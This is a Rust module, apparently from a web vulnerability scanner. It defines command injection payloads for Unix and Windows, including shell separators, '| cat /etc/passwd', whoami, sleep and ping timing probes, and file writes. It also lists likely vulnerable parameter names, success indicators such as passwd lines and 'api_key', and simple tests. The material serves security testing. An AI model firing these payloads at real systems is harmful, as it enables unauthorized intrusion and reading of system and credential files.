//! Command Injection payloads for different operating systems.
//!
//! This module provides payloads for detecting command injection vulnerabilities
//! on Unix/Linux and Windows systems.

/// Command injection payloads for different operating systems
pub const CMD_INJ_PAYLOADS: &[(&str, &str, bool)] = &[
    // Basic command injection
    ("|", "Pipe", false),
    (";", "Semicolon", false),
    ("&", "Ampersand", false),
    ("&&", "Double Ampersand", false),
    ("||", "Double Pipe", false),
    ("`", "Backtick", false),
    ("$", "Dollar (var expansion)", false),
    ("$(", "Command substitution", false),
    // Unix/Linux specific
    ("| ls", "List directory (Unix)", false),
    ("; ls", "List directory with semicolon (Unix)", false),
    ("| cat /etc/passwd", "Read passwd (Unix)", false),
    (
        "; cat /etc/passwd",
        "Read passwd with semicolon (Unix)",
        false,
    ),
    ("| id", "Show user info (Unix)", false),
    ("; id", "Show user info with semicolon (Unix)", false),
    ("| whoami", "Show current user (Unix)", false),
    ("; whoami", "Show current user with semicolon (Unix)", false),
    ("| uname -a", "System info (Unix)", false),
    ("; uname -a", "System info with semicolon (Unix)", false),
    // Windows specific
    ("| dir", "List directory (Windows)", false),
    ("; dir", "List directory with semicolon (Windows)", false),
    ("| whoami", "Show user (Windows)", false),
    ("; whoami", "Show user with semicolon (Windows)", false),
    ("| systeminfo", "System info (Windows)", false),
    (
        "; systeminfo",
        "System info with semicolon (Windows)",
        false,
    ),
    // Time-based payloads (for blind command injection)
    ("| sleep 5", "Sleep 5 seconds (Unix)", true),
    ("; sleep 5", "Sleep 5 seconds with semicolon (Unix)", true),
    ("| ping -c 5 127.0.0.1", "Ping delay (Unix)", true),
    (
        "; ping -c 5 127.0.0.1",
        "Ping delay with semicolon (Unix)",
        true,
    ),
    ("| timeout 5", "Timeout (Unix)", true),
    ("; timeout 5", "Timeout with semicolon (Unix)", true),
    // Windows time-based
    ("| ping -n 5 127.0.0.1", "Ping delay (Windows)", true),
    (
        "; ping -n 5 127.0.0.1",
        "Ping delay with semicolon (Windows)",
        true,
    ),
    ("| timeout 5", "Timeout (Windows)", true),
    ("; timeout 5", "Timeout with semicolon (Windows)", true),
    // File write attempts
    (
        "| echo 'hacked' > /tmp/test.txt",
        "Write file (Unix)",
        false,
    ),
    (
        "; echo 'hacked' > /tmp/test.txt",
        "Write file with semicolon (Unix)",
        false,
    ),
    (
        "| echo hacked > C:\\Windows\\Temp\\test.txt",
        "Write file (Windows)",
        false,
    ),
    // Command chaining
    (
        "| cat /etc/passwd | head -1",
        "Chained commands (Unix)",
        false,
    ),
    (
        "; cat /etc/passwd | head -1",
        "Chained commands with semicolon (Unix)",
        false,
    ),
    // Encoding bypass attempts
    ("%7C", "URL-encoded pipe", false),
    ("%3B", "URL-encoded semicolon", false),
    ("%26", "URL-encoded ampersand", false),
];

/// Parameters that might be vulnerable to command injection
pub const CMD_INJ_PARAMS: &[&str] = &[
    "cmd",
    "command",
    "exec",
    "execute",
    "run",
    "shell",
    "query",
    "q",
    "search",
    "input",
    "data",
    "file",
    "filename",
    "path",
    "url",
    "domain",
    "host",
    "ip",
    "server",
    "address",
    "dest",
    "destination",
    "target",
    "action",
    "ping",
    "nslookup",
    "dig",
    "traceroute",
];

/// Indicators that command injection was successful
pub const CMD_INJ_SUCCESS_INDICATORS: &[&str] = &[
    "root:x:",
    "daemon:x:",
    "bin/x:",
    "[extensions]",
    "[core]",
    "<?php",
    "<?",
    "<html",
    "<!DOCTYPE",
    "root:",
    "total ",
    "drwx",
    "-rw-r",
    "File not found",
    "No such file",
    "Cannot open",
    "Access denied",
    "Permission denied",
    "Forbidden",
    "root@",
    "admin@",
    "password",
    "secret",
    "api_key",
    "token",
    "private",
    "database",
    "mysql",
    "postgres",
];

/// Common shell metacharacters
pub const SHELL_METACHARACTERS: &[char] = &[
    '|', ';', '&', '`', '$', '(', ')', '<', '>', '{', '}', '[', ']', '!', '\\', '\n', '\r',
];

/// Create command injection payloads
pub fn create_cmd_inj_payloads() -> Vec<(&'static str, &'static str, bool)> {
    CMD_INJ_PAYLOADS.to_vec()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn cmd_inj_payloads_not_empty() {
        assert!(!CMD_INJ_PAYLOADS.is_empty());
        assert!(CMD_INJ_PAYLOADS.len() > 10);
    }

    #[test]
    fn cmd_inj_params_not_empty() {
        assert!(!CMD_INJ_PARAMS.is_empty());
    }

    #[test]
    fn cmd_inj_success_indicators_not_empty() {
        assert!(!CMD_INJ_SUCCESS_INDICATORS.is_empty());
    }

    #[test]
    fn shell_metacharacters_not_empty() {
        assert!(!SHELL_METACHARACTERS.is_empty());
    }

    #[test]
    fn create_cmd_inj_payloads_not_empty() {
        let payloads = create_cmd_inj_payloads();
        assert!(!payloads.is_empty());
        assert!(payloads.len() > 10);
    }
}
